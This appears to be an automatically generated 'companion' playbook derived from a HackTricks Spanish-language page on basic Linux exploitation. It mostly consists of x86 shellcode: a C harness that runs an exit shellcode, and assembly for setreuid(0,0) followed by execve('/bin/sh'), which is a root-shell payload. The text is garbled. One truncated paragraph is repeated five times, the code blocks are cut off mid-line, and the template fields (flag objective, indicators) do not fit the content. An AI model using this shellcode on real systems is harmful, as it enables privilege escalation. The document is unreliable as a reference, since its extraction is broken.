# Linux Exploiting (Basic) (SPA)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2C19594FFA3B46E9`
> Repository: shishirsub10/hacktricks
> Original path: exploiting/linux-exploiting-basic-esp/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/exploiting/linux-exploiting-basic-esp/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

Ver interrupciones de kernel: cat /usr/include/i386-linux-gnu/asm/unistd\_32.h | grep “\_\_NR\_” setreuid(0,0); // \_\_NR\_setreuid 70\ execve(“/bin/sh”, args\[], NULL); // \_\_NR\_execve 11\ exit(0); // \_\_NR\_exit 1 xor eax, eax ; limpiamos eax\ xor ebx, ebx ; ebx = 0 pues no hay argumento que pasar\ mov al, 0x01 ; eax = 1 —> \_\_NR\_exit 1\ int 0x80 ; Ejecutar syscall nasm -f elf assembly.asm —> Nos devuelve un .o\ ld assembly.o -o shellcodeout —> Nos da un ejecutable formado por el código ensamblador y podemos sacar los opcodes con objdump\ objdump -d -Mintel ./shellcodeout —> Para ver que efectivamente es nuestra shellcode y sacar los OpCodes Comprobar que la shellcode funciona Para ve

## Concept

Ver interrupciones de kernel: cat /usr/include/i386-linux-gnu/asm/unistd\_32.h | grep “\_\_NR\_” setreuid(0,0); // \_\_NR\_setreuid 70\ execve(“/bin/sh”, args\[], NULL); // \_\_NR\_execve 11\ exit(0); // \_\_NR\_exit 1 xor eax, eax ; limpiamos eax\ xor ebx, ebx ; ebx = 0 pues no hay argumento que pasar\ mov al, 0x01 ; eax = 1 —> \_\_NR\_exit 1\ int 0x80 ; Ejecutar syscall nasm -f elf assembly.asm —> Nos devuelve un .o\ ld assembly.o -o shellcodeout —> Nos da un ejecutable formado por el código ensamblador y podemos sacar los opcodes con objdump\ objdump -d -Mintel ./shellcodeout —> Para ver que efectivamente es nuestra shellcode y sacar los OpCodes Comprobar que la shellcode funciona Para ve

## Objective

Reproduce the documented solution for Linux Exploiting (Basic) (SPA) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2.SHELLCODE
- 2.SHELLCODE** (command 2)
- 2.SHELLCODE** (command 3)

## Tools

gdb, objdump, strings, strace

## Phases

### exploitation: **2.SHELLCODE**

Ver interrupciones de kernel: cat /usr/include/i386-linux-gnu/asm/unistd\_32.h | grep “\_\_NR\_” setreuid(0,0); // \_\_NR\_setreuid 70\ execve(“/bin/sh”, args\[], NULL); // \_\_NR\_execve 11\ exit(0); // \_\_NR\_exit 1 xor eax, eax ; limpiamos eax\ xor ebx, ebx ; ebx = 0 pues no hay argumento que pasar\ mov al, 0x01 ; eax = 1 —> \_\_NR\_exit 1\ int 0x80 ; Ejecutar syscall nasm -f elf assembly.asm —> Nos devuelve un .o\ ld assembly.o -o shellcodeout —> Nos da un ejecutable formado por el código e

Documented artifact:
char shellcode[] = “\x31\xc0\x31\xdb\xb0\x01\xcd\x80”

void main(){
            void (*fp) (void);
            fp = (void *)shellcode;
            fp();
}​

### exploitation: **2.SHELLCODE** (command 2)

Ver interrupciones de kernel: cat /usr/include/i386-linux-gnu/asm/unistd\_32.h | grep “\_\_NR\_” setreuid(0,0); // \_\_NR\_setreuid 70\ execve(“/bin/sh”, args\[], NULL); // \_\_NR\_execve 11\ exit(0); // \_\_NR\_exit 1 xor eax, eax ; limpiamos eax\ xor ebx, ebx ; ebx = 0 pues no hay argumento que pasar\ mov al, 0x01 ; eax = 1 —> \_\_NR\_exit 1\ int 0x80 ; Ejecutar syscall nasm -f elf assembly.asm —> Nos devuelve un .o\ ld assembly.o -o shellcodeout —> Nos da un ejecutable formado por el código e

Documented artifact:
jmp                 0x1f                                        ; Salto al último call
popl                %esi                                       ; Guardamos en ese la dirección al string
movl               %esi, 0x8(%esi)       ; Concatenar dos veces el string (en este caso /bin/sh)
xorl                 %eax, %eax             ; eax = NULL
movb  %eax, 0x7(%esi)     ; Ponemos un NULL al final del primer /bin/sh
movl               %eax, 0xc(%esi)      ; Ponemos un NULL al final del segundo /bin/sh
movl   $0xb, %eax               ; Syscall 11
movl               %esi, %ebx               ; arg1=“/bin/sh”
leal                 0x8(%esi), %ecx      ; arg[2] = {“/bin/sh”, “0”}
leal                 0xc(%esi), %edx      ; arg3 = NULL
int                    $0x80                         ; excve(“/bin/sh”, [“/bin/sh”, NULL], NULL)
xorl                 %ebx, %ebx             ; ebx = NULL
movl   %ebx, %eax            
inc                   %eax                          ; Sy

### exploitation: **2.SHELLCODE** (command 3)

Ver interrupciones de kernel: cat /usr/include/i386-linux-gnu/asm/unistd\_32.h | grep “\_\_NR\_” setreuid(0,0); // \_\_NR\_setreuid 70\ execve(“/bin/sh”, args\[], NULL); // \_\_NR\_execve 11\ exit(0); // \_\_NR\_exit 1 xor eax, eax ; limpiamos eax\ xor ebx, ebx ; ebx = 0 pues no hay argumento que pasar\ mov al, 0x01 ; eax = 1 —> \_\_NR\_exit 1\ int 0x80 ; Ejecutar syscall nasm -f elf assembly.asm —> Nos devuelve un .o\ ld assembly.o -o shellcodeout —> Nos da un ejecutable formado por el código e

Documented artifact:
section .text
global _start
_start:
xor                  eax, eax                     ;Limpieza
mov                al, 0x46                      ; Syscall 70
xor                  ebx, ebx                     ; arg1 = 0
xor                  ecx, ecx                     ; arg2 = 0
int                    0x80                           ; setreuid(0,0)
xor                  eax, eax                     ; eax = 0
push   eax                             ; “\0”
push               dword 0x68732f2f ; “//sh”
push               dword 0x6e69622f; “/bin”
mov                ebx, esp                     ; arg1 = “/bin//sh\0”
push               eax                             ; Null -> args[1]
push               ebx                             ; “/bin/sh\0” -> args[0]
mov                ecx, esp                     ; arg2 = args[]
mov                al, 0x0b                      ; Syscall 11
int                    0x80                           ; excve(“/bin/sh”, args[“/bin/sh”, “N

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `exploiting/linux-exploiting-basic-esp/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/exploiting/linux-exploiting-basic-esp/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
